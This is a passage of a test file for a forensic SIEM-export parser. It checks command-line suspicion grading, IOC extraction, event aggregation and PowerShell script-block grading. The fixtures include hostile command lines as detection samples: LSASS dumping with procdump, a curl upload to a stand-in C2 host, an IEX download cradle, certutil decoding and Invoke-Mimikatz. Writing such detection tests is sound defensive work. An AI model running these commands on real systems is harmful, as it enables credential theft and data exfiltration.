    expect(cleanIp("C:\\Windows\\System32\\cmd.exe")).toBe("");
  });
  it("still accepts real IPv6 addresses, full and compressed forms", () => {
    expect(cleanIp("2001:0db8:85a3:0000:0000:8a2e:0370:7334")).toBe(
      "2001:0db8:85a3:0000:0000:8a2e:0370:7334",
    );
    expect(cleanIp("2001:db8::8a2e:370:7334")).toBe("2001:db8::8a2e:370:7334");
    expect(cleanIp("fe80::1")).toBe(""); // link-local excluded
    expect(cleanIp("::")).toBe(""); // unspecified, in NOISE_IP
  });
  it("still accepts IPv4 and strips the IPv4-mapped IPv6 prefix", () => {
    expect(cleanIp("10.0.0.5")).toBe("10.0.0.5");
    expect(cleanIp("::ffff:10.0.0.5")).toBe("10.0.0.5");
    expect(cleanIp("127.0.0.1")).toBe(""); // loopback, in NOISE_IP
  });
});

describe("isSuspiciousCmd — #199 tradecraft grading", () => {
  it("strong: a renamed LSASS dumper identified by its arguments", () => {
    expect(
      isSuspiciousCmd("C:\\Windows\\Temp\\wdi-svc.exe", "wdi-svc.exe -p lsass -o C:\\Windows\\Temp\\lsa.dmp"),
    ).toBe("strong");
    expect(isSuspiciousCmd("x.exe", "procdump64.exe -ma lsass.exe out.dmp")).toBe("strong");
  });
  it("weak: execution from a user-writable / staging path", () => {
    expect(isSuspiciousCmd("C:\\Users\\m\\AppData\\Roaming\\x.exe", "x.exe --svc")).toBe("weak");
    expect(isSuspiciousCmd("/tmp/payload", "/tmp/payload")).toBe("weak");
    // C:\ProgramData recurs as ransomware/dropper staging ground across the report corpus.
    expect(isSuspiciousCmd("C:\\ProgramData\\msidxsvc.exe", "msidxsvc.exe --svc")).toBe("weak");
  });
  it("weak: bulk DB dump + curl file upload (collection / exfil)", () => {
    expect(
      isSuspiciousCmd("/usr/bin/mysqldump", "mysqldump -u app -psecret prod customers payment_methods"),
    ).toBe("weak");
    expect(isSuspiciousCmd("/usr/bin/curl", "curl -X POST https://c2.example/api -F data=@/tmp/x.gz")).toBe(
      "weak",
    );
  });
  it("null: benign system binary running a benign command", () => {
    expect(isSuspiciousCmd("C:\\Windows\\System32\\whoami.exe", "whoami /all")).toBe(null);
    expect(isSuspiciousCmd("/usr/bin/id", "id")).toBe(null);
  });

  // An EVERYDAY LOLBin name is not a verdict. cmd.exe and powershell.exe run continuously on a
  // healthy managed endpoint, so grading them Medium on the image alone put thousands of benign
  // process creations above the forensic gate and buried the rare real one.
  it("null: an everyday LOLBin with an ordinary command line", () => {
    expect(isSuspiciousCmd("C:\\Windows\\System32\\cmd.exe", "cmd.exe /c dir C:\\Reports")).toBe(null);
    expect(
      isSuspiciousCmd(
        "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        "powershell.exe -File C:\\Scripts\\Inventory.ps1",
      ),
    ).toBe(null);
    expect(isSuspiciousCmd("C:\\Windows\\System32\\net.exe", "net use Z: \\\\fs01\\share")).toBe(null);
    expect(isSuspiciousCmd("C:\\Windows\\System32\\msiexec.exe", "msiexec.exe /i app.msi /qn")).toBe(null);
  });

  it("weak: the SAME everyday LOLBin once the command line carries a signal", () => {
    expect(isSuspiciousCmd("C:\\Windows\\System32\\cmd.exe", "cmd.exe /c powershell -enc SQBFAFgA")).toBe(
      "weak",
    );
    expect(isSuspiciousCmd("C:\\Windows\\Temp\\cmd.exe", "cmd.exe /c dir")).toBe("weak");
  });

  it("weak: an UNCOMMON LOLBin still grades on the image alone", () => {
    expect(isSuspiciousCmd("C:\\Windows\\System32\\mshta.exe", "mshta.exe https://x.example/a.hta")).toBe(
      "weak",
    );
    expect(isSuspiciousCmd("C:\\Windows\\System32\\certutil.exe", "certutil.exe -decode a.txt b.exe")).toBe(
      "weak",
    );
    expect(isSuspiciousCmd("C:\\Windows\\System32\\installutil.exe", "installutil.exe /u x.dll")).toBe(
      "weak",
    );
  });
});

// The benign-source sets are keyed on the image BASENAME, which is the one thing an attacker gets
// for free. SUSP_PATH alone could not close that: it lists the STAGING directories, so a payload
// named svchost.exe dropped somewhere it does not cover inherited the full downgrade.
describe("isTrustedSystemImage — name-based trust needs the matching path (#198 follow-up)", () => {
  it("trusts a system path", () => {
    expect(isTrustedSystemImage("C:\\Windows\\System32\\svchost.exe")).toBe(true);
    expect(isTrustedSystemImage("C:\\Windows\\System32\\wbem\\WmiPrvSE.exe")).toBe(true);
    expect(isTrustedSystemImage("C:\\Windows\\SysWOW64\\svchost.exe")).toBe(true);
    expect(
      isTrustedSystemImage("C:\\Program Files\\Windows Defender Advanced Threat Protection\\MsSense.exe"),
    ).toBe(true);
    expect(
      isTrustedSystemImage("C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\4.18\\MsMpEng.exe"),
    ).toBe(true);
  });

  it("does NOT trust a system NAME sitting outside a system path", () => {
    expect(isTrustedSystemImage("C:\\Windows\\svchost.exe")).toBe(false); // the DLL-hijack drop
    expect(isTrustedSystemImage("C:\\Users\\Public\\svchost.exe")).toBe(false);
    expect(isTrustedSystemImage("D:\\Apps\\vendor\\csrss.exe")).toBe(false);
  });

  it("reads a forward-slash path as the same path — many SIEMs normalize the separator", () => {
    // Both path regexes are written with backslashes. Without folding the separator first, every
    // benign Defender / core-OS event on a normalizing feed failed the allowlist and was regraded.
    expect(isTrustedSystemImage("C:/Windows/System32/svchost.exe")).toBe(true);
    expect(isTrustedSystemImage("C:/ProgramData/Microsoft/Windows Defender/Platform/4.18/MsMpEng.exe")).toBe(
      true,
    );
    // The mirror-image hole closes with it: a masquerade under C:/Users/Public/ used to slip past
    // SUSP_PATH for exactly the same reason.
    expect(isTrustedSystemImage("C:/Users/Public/svchost.exe")).toBe(false);
    expect(isTrustedSystemImage("C:/Windows/svchost.exe")).toBe(false);
  });

  it("keeps name-based trust when the feed forwarded no path at all", () => {
    // Tightening this case would regrade every Defender LSASS access on a basename-only feed as
    // credential dumping — a worse trade than the masquerade the allowlist closes.
    expect(isTrustedSystemImage("svchost.exe")).toBe(true);
    expect(isTrustedSystemImage("")).toBe(true);
  });
});

describe("parseSiemExport — aggregation & volume", () => {
  it("collapses identical repetitive events into one counted row with a time range", () => {
    const copies = Array.from({ length: 5 }, (_, i) => ({
      ...LOGON_4624,
      "@timestamp": `2017-03-20T06:4${i}:00.000Z`,
    }));
    const r = parseSiemExport(elastic(...copies));
    expect(r.events).toHaveLength(1);
    expect(r.events[0].count).toBe(5);
    expect(r.events[0].timestamp).toBe("2017-03-20T06:40:00.000Z"); // earliest
    expect(r.events[0].endTimestamp).toBe("2017-03-20T06:44:00.000Z"); // latest
    expect(r.total).toBe(5);
    expect(r.groups).toBe(1);
  });

  it("keeps distinct events (different user / source IP) separate", () => {
    const a = LOGON_4624;
    const b = { ...LOGON_4624, event_data: { ...LOGON_4624.event_data, TargetUserName: "alice" } };
    const r = parseSiemExport(elastic(a, b));
    expect(r.events).toHaveLength(2);
  });

  it("honors the maxEvents cap and reports dropped records", () => {
    const distinct = Array.from({ length: 10 }, (_, i) => ({
      ...LOGON_4624,
      event_data: { ...LOGON_4624.event_data, TargetUserName: `u${i}` },
    }));
    const r = parseSiemExport(elastic(...distinct), { maxEvents: 3 });
    expect(r.events).toHaveLength(3);
    expect(r.dropped).toBe(7);
  });

  it("applies a minSeverity floor (drops Info-level logoff noise)", () => {
    const logoff = {
      "@timestamp": "t",
      log_name: "Security",
      computer_name: "H",
      event_id: 4634,
      event_data: { TargetUserName: "x" },
    };
    const all = parseSiemExport(elastic(logoff, FAILED_4625));
    expect(all.events).toHaveLength(2);
    const floored = parseSiemExport(elastic(logoff, FAILED_4625), { minSeverity: "Low" });
    expect(floored.events.map((e) => e.description.match(/EID (\d+)/)![1])).toEqual(["4625"]);
  });
});

// A Windows aggregation key used to name the channel, the EID, the accounts and the subject — and
// never the host. Aggregation is on by default, so ONE attacker action taken on N machines
// collapsed into one row that names exactly one of them, and the other N-1 machines vanished from
// the case: from the timeline, from `assetGraph` (which builds from `event.asset`), and from the
// provenance of every IOC scraped off the merged-away rows. `count: N` was the only trace left,
// and it cannot say whether N is repeats on one host or one repeat on N hosts (#659).
//
// The host now keys the group, as it already did for `mapGeneric` in this same module, for THOR
// (thorRowMap.ts, whose key comment describes this exact loss), for Hayabusa and for every ecar
// mapper. The cost is real and accepted: an estate where 500 workstations log the same benign 4624
// now yields 500 rows, not 1. That is the trade this repo has already chosen once, in
// networkTokens.ts: a silent merge is a report-integrity failure the analyst cannot see, while an
// unmerged repeat is timeline noise they can.
describe("parseSiemExport — one action on N hosts stays N events (#659)", () => {
  const on = (host: string, rec: Record<string, unknown>) => ({ ...rec, computer_name: host });

  it("keeps the same service install on two servers as two events, each naming its own host", () => {
    const r = parseSiemExport(elastic(on("SRV-A", SVC_7045), on("SRV-B", SVC_7045)));
    expect(r.events).toHaveLength(2);
    expect(r.events.map((e) => e.asset).sort()).toEqual(["SRV-A", "SRV-B"]);
    // Each row's own text must name its own host — not the surviving row's.
    for (const e of r.events) expect(e.description).toContain(`@ ${e.asset}`);
  });

  it("keeps the same account logging on to a DC and a workstation as two events", () => {
    const r = parseSiemExport(elastic(on("DC-01", LOGON_4624), on("WS-77", LOGON_4624)));
    expect(r.events).toHaveLength(2);
    expect(r.events.map((e) => e.asset).sort()).toEqual(["DC-01", "WS-77"]);
  });

  it("keeps the same process creation on two workstations as two events", () => {
    const r = parseSiemExport(elastic(on("WS-01", SYSMON_PROC), on("WS-99", SYSMON_PROC)));
    expect(r.events).toHaveLength(2);
  });

  it("still merges genuine repeats on ONE host into a counted row", () => {
    const copies = Array.from({ length: 4 }, (_, i) => ({
      ...on("SRV-A", SVC_7045),
      "@timestamp": `2017-03-20T10:0${i}:00.000Z`,
    }));
    const r = parseSiemExport(elastic(...copies));
    expect(r.events).toHaveLength(1);
    expect(r.events[0].count).toBe(4);
  });

  it("treats a host spelled in different cases as one host", () => {
    const r = parseSiemExport(elastic(on("SRV-A", SVC_7045), on("srv-a", SVC_7045)));
    expect(r.events).toHaveLength(1);
    expect(r.events[0].count).toBe(2);
  });

  it("still merges repeats in an export that names no host at all", () => {
    const anon = { ...SVC_7045 };
    delete (anon as Record<string, unknown>).computer_name;
    const r = parseSiemExport(elastic(anon, anon));
    expect(r.events).toHaveLength(1);
    expect(r.events[0].count).toBe(2);
  });
});

describe("parseSiemExport — generic (non-Windows) SIEM/EDR fallback", () => {
  it("maps an arbitrary EDR record using field auto-detection (time/host/severity/message)", () => {
    const edr = {
      vendor: "CrowdStrike",
      "@timestamp": "2026-01-02T03:04:05Z",
      hostname: "LAPTOP-7",
      severity: "high",
      message: "Suspicious PowerShell execution detected",
      sha256: "a".repeat(64),
      dest_ip: "203.0.113.9",
    };
    const r = parseSiemExport(JSON.stringify([edr]));
    expect(r.events).toHaveLength(1);
    const e = r.events[0];
    expect(e.severity).toBe("High");
    expect(e.asset).toBe("LAPTOP-7");
    expect(e.timestamp).toBe("2026-01-02T03:04:05Z");
    expect(e.description).toContain("CrowdStrike");
    expect(e.description).toContain("Suspicious PowerShell");
    const vals = r.iocs.map((i) => `${i.type}:${i.value}`);
    expect(vals).toContain("hash:" + "a".repeat(64));
    expect(vals).toContain("ip:203.0.113.9");
  });

  it("scrapes indicators embedded in the free-text message, not just IP-named fields", () => {
    // An SSH auth line where the source IP lives INSIDE the message — no dedicated ip/src_ip field.
    // Without free-text scraping the IP shows in the timeline but never becomes an IOC.
    const ssh = {
      "@timestamp": "2024-05-14T14:20:09.941Z",
      host: "PROXY-BO-01",
      message: "Failed password for svc_mgmt from 10.44.20.20 port 52310 on PROXY-BO-01",
    };
    const r = parseSiemExport(JSON.stringify([ssh]));
    const vals = r.iocs.map((i) => `${i.type}:${i.value}`);
    expect(vals).toContain("ip:10.44.20.20"); // internal RFC1918 source kept
  });

  it("scrapes a URL/domain/hash from message text but skips internal .local hostnames", () => {
    const rec = {
      "@timestamp": "2024-05-14T14:20:09.941Z",
      host: "WS-1",
      message:
        "Download from http://evil.example.com/payload.bin sha256 " +
        "b".repeat(64) +
        " observed on WS-MPATEL-01.northstar-branch.local",
    };
    const vals = parseSiemExport(JSON.stringify([rec])).iocs.map((i) => `${i.type}:${i.value}`);
    expect(vals).toContain("url:http://evil.example.com/payload.bin");
    expect(vals).toContain("domain:evil.example.com");
    expect(vals).toContain("hash:" + "b".repeat(64));
    expect(vals.some((v) => v.includes(".local"))).toBe(false); // AD hostname not flooded into IOCs
  });

  it("does not create a domain IOC from a STRUCTURED hostname/fqdn column when it's an internal zone (.lan/.local/etc.) — same skip the free-text scraper already applies", () => {
    const rec = {
      "@timestamp": "2024-05-14T14:20:09.941Z",
      message: "host telemetry",
      hostname: "CLIENT01.lan",
      fqdn: "WIN10.corp.local",
    };
    const vals = parseSiemExport(JSON.stringify([rec])).iocs.map((i) => `${i.type}:${i.value}`);
    expect(vals.some((v) => v.startsWith("domain:"))).toBe(false);
  });

  it("still creates a domain IOC from a structured hostname column for a real external domain", () => {
    const rec = {
      "@timestamp": "2024-05-14T14:20:09.941Z",
      message: "host telemetry",
      hostname: "evil-c2.example.com",
    };
    const vals = parseSiemExport(JSON.stringify([rec])).iocs.map((i) => `${i.type}:${i.value}`);
    expect(vals).toContain("domain:evil-c2.example.com");
  });

  it("does not treat dotted config/artifact identifiers as domains (no real TLD)", () => {
    // Velociraptor/DetectRaptor artifact ids and JSON-schema field paths are dot-separated but end
    // in a made-up "TLD" (amcache, precondition, …) — they used to slip past the free-text domain
    // scraper and pollute the IOC list with junk like "domain: artifacts.precondition".
    const sink = new Map<string, SiemIoc>();
    textIocs(
      "Detection.Query field referenced artifacts.precondition and " +
        "detectraptor.windows.detection.amcache while validating the artifact.export block",
      sink,
    );
    const vals = [...sink.values()].map((i) => i.value);
    expect(vals).not.toContain("artifacts.precondition");
    expect(vals).not.toContain("detectraptor.windows.detection.amcache");
    expect(vals.some((v) => v.startsWith("artifacts."))).toBe(false);
  });

  it('parses Kibana display-format timestamps ("May 7, 2026 @ 16:31:04.000") to UTC ISO', () => {
    const rec = { "@timestamp": "May 7, 2026 @ 16:31:04.000", host: "h", message: "x" };
    const e = parseSiemExport(JSON.stringify([rec])).events[0];
    expect(e.timestamp).toBe("2026-05-07T16:31:04.000Z");
  });

  it("maps a numeric risk score to a severity band", () => {
    const rec = { timestamp: "2026-01-01T00:00:00Z", host: "h", risk_score: 95, name: "Beacon" };
    const r = parseSiemExport(JSON.stringify([rec]));
    expect(r.events[0].severity).toBe("Critical");
  });

  it("uses `desc` as the description and `@timestamp` for time (Elastic mp_timeline push)", () => {
    // The flat shape the extension's Elastic adapter produces after unwrapping docvalue `fields`.
    const rec = {
      _id: "M_cWzJ4",
      _index: "mp_timeline",
      _version: 1,
      _ignored: "desc.keyword",
      "@timestamp": "2026-06-03T08:42:12.000Z",
      desc: "HKU\\S-1-5-21\\Software\\Trigona\\Wallpaper",
      action: "MOD",
      type: "REG",
    };
    const e = parseSiemExport(JSON.stringify([rec])).events[0];
    expect(e.timestamp).toBe("2026-06-03T08:42:12.000Z");
    expect(e.description).toContain("Trigona");
    expect(e.description).not.toContain("_index");
    expect(e.description).not.toContain("_ignored");
  });

  it("summarizes salient fields (not ES metadata) when there's no message field (DetectRaptor MFT)", () => {
    const rec = {
      _id: "x1",
      _index: "artifact_detectraptor_windows_detection_mft",
      _version: 1,
      "@timestamp": "2026-01-28T09:47:39.493Z",
      "Detection.StringHit": "PsExec.exe",
      "Detection.KeywordRegex": "psexec\\.exe$|psexec64\\.exe$|remcom\\.exe$",
      "Artifact.keyword": "DetectRaptor.Windows.Detection.MFT",
      FlowId: "F.D7U8JESNJITC2",
    };
    const e = parseSiemExport(JSON.stringify([rec])).events[0];
    expect(e.timestamp).toBe("2026-01-28T09:47:39.493Z");
    expect(e.description).toContain("PsExec.exe");
    expect(e.description).not.toContain("_id=");
    expect(e.description).not.toContain("_version");
  });
});

describe("parseSiemExport — robustness", () => {
  it("returns an empty result for empty / non-JSON input without throwing", () => {
    expect(parseSiemExport("").total).toBe(0);
    expect(parseSiemExport("   ").events).toEqual([]);
    expect(parseSiemExport("not json at all").total).toBe(0);
  });
});

describe("textIocs — Windows account SID extraction (#221)", () => {
  const scrape = (text: string): SiemIoc[] => {
    const sink = new Map<string, SiemIoc>();
    textIocs(text, sink);
    return [...sink.values()];
  };

  it("extracts a domain/account SID (S-1-5-21-…-RID) as a `sid` IOC, upper-cased", () => {
    const iocs = scrape("Logon by S-1-5-21-1004336348-1177238915-682003330-1107 succeeded");
    // #1459: a value scraped from free text carries provenance "mentioned".
    expect(iocs).toContainEqual({
      type: "sid",
      value: "S-1-5-21-1004336348-1177238915-682003330-1107",
      provenance: "mentioned",
    });
  });

  it("extracts the account SID of a user on an Entra-joined computer (#4253)", () => {
    const iocs = scrape("Logon by s-1-12-1-1444444444-1255555555-2666666666-3777777777 succeeded");
    expect(iocs).toContainEqual({
      type: "sid",
      value: "S-1-12-1-1444444444-1255555555-2666666666-3777777777",
      provenance: "mentioned",
    });
    expect(scrape("S-1-12-1-1444444444-1255555555-2666666666 seen").filter((i) => i.type === "sid")).toEqual(
      [],
    );
  });

  it("normalizes case so a lower-case rendering dedupes with the canonical form", () => {
    const iocs = scrape("s-1-5-21-1-2-3-500 and S-1-5-21-1-2-3-500");
    expect(iocs.filter((i) => i.type === "sid")).toHaveLength(1);
    expect(iocs[0].value).toBe("S-1-5-21-1-2-3-500");
  });

  it("does NOT flood on well-known service/builtin SIDs (S-1-5-18, S-1-5-32-544)", () => {
    const iocs = scrape("SYSTEM S-1-5-18 and Administrators S-1-5-32-544 ran the task");
    expect(iocs.filter((i) => i.type === "sid")).toHaveLength(0);
  });
});

describe("row-scoped IOC provenance (aggKey plumbing)", () => {
  it("stamps the surviving event's aggKey and tags its IOCs with sourceAggKeys", () => {
    const parsed = parseSiemExport(elastic(SYSMON_PROC));
    expect(parsed.events).toHaveLength(1);
    const hashIoc = parsed.iocs.find((i) => i.type === "hash" && i.value.includes("425a1a21"));
    expect(hashIoc?.sourceAggKeys).toHaveLength(1);
  });

  it("mergeRowIocs unions sourceAggKeys when the same value recurs across rows", () => {
    const fileSink = new Map<string, SiemIoc>();
    const rowSink1 = new Map<string, SiemIoc>([
      ["domain:evil.example.com", { type: "domain", value: "evil.example.com" }],
    ]);
    mergeRowIocs(fileSink, rowSink1, "agg-1");
    const rowSink2 = new Map<string, SiemIoc>([
      ["domain:evil.example.com", { type: "domain", value: "evil.example.com" }],
    ]);
    mergeRowIocs(fileSink, rowSink2, "agg-2");
    expect(fileSink.get("domain:evil.example.com")?.sourceAggKeys).toEqual(["agg-1", "agg-2"]);
  });

  it("mergeRowIocs with no aggKey merges the value without tagging it", () => {
    const fileSink = new Map<string, SiemIoc>();
    const rowSink = new Map<string, SiemIoc>([["ip:1.2.3.4", { type: "ip", value: "1.2.3.4" }]]);
    mergeRowIocs(fileSink, rowSink);
    expect(fileSink.get("ip:1.2.3.4")?.sourceAggKeys).toBeUndefined();
  });

  it("resolveExtractedFrom maps sourceAggKeys through an aggKey->id lookup", () => {
    const iocs: SiemIoc[] = [
      { type: "domain", value: "evil.example.com", sourceAggKeys: ["agg-1", "agg-2"] },
      { type: "ip", value: "9.9.9.9" },
    ];
    const eventIdByAggKey = new Map([
      ["agg-1", "e001"],
      ["agg-2", "e002"],
    ]);
    const resolved = resolveExtractedFrom(iocs, eventIdByAggKey);
    expect(resolved[0].extractedFrom).toEqual(["e001", "e002"]);
    expect(resolved[1].extractedFrom).toBeUndefined();
  });

  it("resolveExtractedFrom drops an aggKey that never resolved (event capped away)", () => {
    const iocs: SiemIoc[] = [{ type: "domain", value: "x.com", sourceAggKeys: ["agg-1", "agg-missing"] }];
    const eventIdByAggKey = new Map([["agg-1", "e001"]]);
    expect(resolveExtractedFrom(iocs, eventIdByAggKey)[0].extractedFrom).toEqual(["e001"]);
  });
});

describe("maxEventsDefault", () => {
  const ORIGINAL = process.env.DFIR_MAX_EVENTS;
  afterEach(() => {
    if (ORIGINAL === undefined) delete process.env.DFIR_MAX_EVENTS;
    else process.env.DFIR_MAX_EVENTS = ORIGINAL;
  });

  it("falls back to 2000 when unset", () => {
    delete process.env.DFIR_MAX_EVENTS;
    expect(maxEventsDefault()).toBe(2000);
  });

  it("honors a positive override", () => {
    process.env.DFIR_MAX_EVENTS = "50000";
    expect(maxEventsDefault()).toBe(50000);
  });

  it("floors a fractional override", () => {
    process.env.DFIR_MAX_EVENTS = "150.9";
    expect(maxEventsDefault()).toBe(150);
  });

  it("falls back to 2000 for 0 instead of treating it as unlimited", () => {
    process.env.DFIR_MAX_EVENTS = "0";
    expect(maxEventsDefault()).toBe(2000);
  });

  it("falls back to 2000 for a negative value", () => {
    process.env.DFIR_MAX_EVENTS = "-5";
    expect(maxEventsDefault()).toBe(2000);
  });

  it("falls back to 2000 for an unparseable value", () => {
    process.env.DFIR_MAX_EVENTS = "20oo";
    expect(maxEventsDefault()).toBe(2000);
  });
});

describe("textIocs — ReDoS guard (#249)", () => {
  // "x.x.x.x…" with no valid TLD is the bait: every start position looks like the beginning of a
  // domain and only fails at the very end.
  const bait = (kb: number) => "x.".repeat(kb * 512);

  it("scans a long pathological domain-like string without hanging", () => {
    const sink = new Map();
    const start = Date.now();
    textIocs(bait(100), sink);
    // Unbounded, the label loop made this quadratic and 100 KB took ~10s.
    expect(Date.now() - start).toBeLessThan(2000);
    expect(sink.size).toBe(0); // nothing here has a valid TLD
  });

  it("costs LINEAR time in the input, not quadratic", () => {
    // The wall-clock bound above only says "fast enough on this machine today"; what actually
    // protects the server is the SHAPE of the curve, because textIocs runs once per record and
    // maxEvents caps only the events emitted, not the records mapped. Measured with the shared
    // growth harness (tests/helpers/growth.ts, from loadTest): CPU time, batched, best-of-3. Over an
    // 8x input (10 KB → 80 KB), linear costs ~8x and quadratic ~64x; the limit is 32x the
    // baseline + 25 CPU-ms, so timer grain and runner load cannot fail it (#2444).
    expectLinearScan("textIocs", (kb) => textIocs(bait(kb), new Map()), 10);
  });

  it("still extracts a domain that sits past where the old 10 KB input cap fell", () => {
    const sink = new Map<string, SiemIoc>();
    textIocs(`${"filler word ".repeat(2000)} beacon.evil.com`, sink); // ~24 KB of prefix
    expect([...sink.values()]).toContainEqual({
      type: "domain",
      value: "beacon.evil.com",
      provenance: "mentioned", // #1459: read from free text
    });
  });

  it("extracts a domain whose label count is within the DNS limit", () => {
    const sink = new Map<string, SiemIoc>();
    const deep = `${"a.".repeat(120)}com`; // 121 labels — legal, if unusual
    textIocs(deep, sink);
    expect([...sink.values()]).toContainEqual({ type: "domain", value: deep, provenance: "mentioned" });
  });
});

// Two mapped events can legitimately share an aggKey while differing in severity — a Velociraptor
// artifact whose per-row severity depends on row content (e.g. PersistenceSniper's IsLolbin), merged
// against a digit-stripped key that folds the same finding across two user SIDs. worst()-ing only the
// severity number would leave the displayed description/path/hashes pinned to whichever row arrived
// first, so an analyst could see a High-severity row whose text describes something benign — with no
// visible reason for the grade. #657.
describe("aggregateEvents — severity/description consistency across a merge", () => {
  function m(p: Partial<MappedEvent> & { severity: MappedEvent["severity"] }): MappedEvent {
    return {
      timestamp: "2026-06-01T00:00:00Z",
      description: "d",
      mitre: [],
      aggKey: "k",
      ...p,
    };
  }

  it("promotes the WHOLE displayed record — not just the number — when a later row is more severe", () => {
    const { events } = aggregateEvents([
      m({ severity: "Info", description: "benign twin", path: "C:\\benign.exe" }),
      m({ severity: "High", description: "actual LOLBin", path: "C:\\evil.exe" }),
    ]);
    expect(events).toHaveLength(1);
    expect(events[0].severity).toBe("High");
    // The description and path must describe the SAME row that earned the High grade — not a
    // Frankenstein of the first row's text under the second row's severity.
    expect(events[0].description).toBe("actual LOLBin");
    expect(events[0].path).toBe("C:\\evil.exe");
    expect(events[0].count).toBe(2);
  });

  it("keeps the first row's record when a later merged row is LESS severe (no downgrade, no swap)", () => {
    const { events } = aggregateEvents([
      m({ severity: "High", description: "actual LOLBin", path: "C:\\evil.exe" }),
      m({ severity: "Info", description: "benign twin", path: "C:\\benign.exe" }),
    ]);
    expect(events[0].severity).toBe("High");
    expect(events[0].description).toBe("actual LOLBin");
    expect(events[0].path).toBe("C:\\evil.exe");
  });

  it("still unions mitre/sources across the merge even when identity fields are promoted", () => {
    const { events } = aggregateEvents([
      m({ severity: "Info", description: "benign twin", mitre: ["T1547.001"], sources: ["Velociraptor"] }),
      m({ severity: "High", description: "actual LOLBin", mitre: ["T1574.002"], sources: ["THOR"] }),
    ]);
    expect(events[0].mitreTechniques.sort()).toEqual(["T1547.001", "T1574.002"]);
    expect(events[0].sources?.sort()).toEqual(["THOR", "Velociraptor"]);
  });

  it("does not leave a stale field from the first row on the promoted record", () => {
    // First row carries a sha256 the second row doesn't have — after promotion to the second row's
    // identity, that hash must NOT still be attached (it would misattribute it to the wrong file).
    const { events } = aggregateEvents([
      m({ severity: "Info", description: "benign twin", sha256: "a".repeat(64) }),
      m({ severity: "High", description: "actual LOLBin" }),
    ]);
    expect(events[0].sha256).toBeUndefined();
  });

  it("combines sharingMarking across a merge — a real marking survives even on the LESS severe row (#933 item 21)", () => {
    // The severity-promoted row carries NO marking; unlike sha256/path above (identity fields
    // that reset on promotion), a marking must still be honored — it is a fact about the
    // underlying intelligence, not about which row's text is currently displayed.
    const { events } = aggregateEvents([
      m({ severity: "Info", description: "benign twin", sharingMarking: { label: "RED" } }),
      m({ severity: "High", description: "actual LOLBin" }),
    ]);
    expect(events[0].sharingMarking).toEqual({ label: "RED" });
  });

  it("keeps the tighter of two real markings when both rows carry one", () => {
    const { events } = aggregateEvents([
      m({ severity: "Info", description: "a", sharingMarking: { label: "GREEN" } }),
      m({ severity: "High", description: "b", sharingMarking: { label: "AMBER" } }),
    ]);
    expect(events[0].sharingMarking).toEqual({ label: "AMBER" });
  });
});

// A System-log 7045 record names the binary in ImagePath, not the Security-log 4697 spelling
// ServiceFileName. Dropping it leaves an analyst — or a model — with a service DISPLAY NAME and
// nothing to judge it by, which is how a stock Intel NIC driver gets read as a fake driver name
// planted to blend into Services.msc. The image path is the field that settles it.
describe("service installation (System 7045)", () => {
  const svc = (data: Record<string, string>) => ({
    "@timestamp": "2026-08-26T13:50:08.000Z",
    log_name: "System",
    computer_name: "DESKTOP-LAB01",
    event_id: 7045,
    level: "Information",
    event_data: data,
  });

  it("renders ImagePath, ServiceType and StartType", () => {
    const r = parseSiemExport(
      elastic(
        svc({
          ServiceName: "Intel(R) PRO/1000 PCI Express Network Connection Driver I",
          ImagePath: "\\SystemRoot\\System32\\drivers\\e1i68x64.sys",
          ServiceType: "kernel mode driver",
          StartType: "demand start",
        }),
      ),
    );
    const d = r.events[0].description;
    expect(d).toContain("ImagePath=\\SystemRoot\\System32\\drivers\\e1i68x64.sys");
    expect(d).toContain("ServiceType=kernel mode driver");
    expect(d).toContain("StartType=demand start");
  });

  it("still renders the Security-log ServiceFileName spelling", () => {
    const r = parseSiemExport(
      elastic(svc({ ServiceName: "EvilSvc", ServiceFileName: "C:\\Windows\\Temp\\evil.exe" })),
    );
    expect(r.events[0].description).toContain("ServiceFileName=C:\\Windows\\Temp\\evil.exe");
  });

  // ImagePath reached the DESCRIPTION but none of the structured fields, so a System-log service
  // install shipped with no `path`, no file IOC and no canonical service executable — while the
  // Security-log 4697 spelling of the same event shipped all three. Every consumer keyed on the
  // structured field (path-matching tagger rules, the IOC list, correlation) saw an empty service.
  it("carries ImagePath into path, the file IOC list, and the canonical service executable", () => {
    const r = parseSiemExport(
      elastic(svc({ ServiceName: "EvilSvc", ImagePath: "C:\\Windows\\Temp\\evil.exe" })),
    );
    expect(r.events[0].path).toBe("C:\\Windows\\Temp\\evil.exe");
    expect(r.iocs.map((i) => `${i.type}:${i.value}`)).toContain("file:C:\\Windows\\Temp\\evil.exe");
    expect(r.events[0].canonical?.service?.executable).toBe("C:\\Windows\\Temp\\evil.exe");
  });

  // ServiceFileName stays the preferred spelling when a record carries both.
  it("prefers ServiceFileName over ImagePath when a record carries both", () => {
    const r = parseSiemExport(
      elastic(
        svc({
          ServiceName: "EvilSvc",
          ServiceFileName: "C:\\Windows\\Temp\\evil.exe",
          ImagePath: "C:\\Windows\\Temp\\other.exe",
        }),
      ),
    );
    expect(r.events[0].path).toBe("C:\\Windows\\Temp\\evil.exe");
    expect(r.events[0].canonical?.service?.executable).toBe("C:\\Windows\\Temp\\evil.exe");
  });
});

// A 4104 arrives at Info because script-block logging is telemetry, not a verdict — and Info is
// below the forensic floor, so the AI never sees it. That is correct for the bulk of script blocks
// and wrong for the ones that carry the intrusion: an IEX download cradle or an in-memory Mimikatz
// invocation was graded by NOTHING. The command line beside it in the same case was graded by three
// deterministic tables; the script block, which is the same executable content, was graded by none.
describe("PowerShell script block grading (EID 4104)", () => {
  const sb = (text: string) => ({
    "@timestamp": "2026-08-26T13:50:08.000Z",
    log_name: "Microsoft-Windows-PowerShell/Operational",
    computer_name: "WKSTN-1",
    event_id: 4104,
    event_data: { ScriptBlockText: text },
  });
  const graded = (text: string) => parseSiemExport(elastic(sb(text))).events[0];

  it("leaves an ordinary script block at Info with no technique", () => {
    const e = graded("Get-ChildItem C:\\logs | Measure-Object -Property Length -Sum");
    expect(e.severity).toBe("Info");
    expect(e.mitreTechniques).toEqual([]);
  });

  it("promotes a download cradle to Medium and names PowerShell execution", () => {
    const e = graded("IEX (New-Object Net.WebClient).DownloadString('http://evil.tld/a.ps1')");
    expect(e.severity).toBe("Medium");
    expect(e.mitreTechniques).toContain("T1059.001");
  });

  it("promotes an encoded / obfuscated block to Medium", () => {
    expect(graded("$x = [Convert]::FromBase64String($payload); IEX $x").severity).toBe("Medium");
  });

  it("promotes in-memory credential dumping to High with the credential-access technique", () => {
    const e = graded("Invoke-Mimikatz -DumpCreds -ComputerName DC01");
    expect(e.severity).toBe("High");
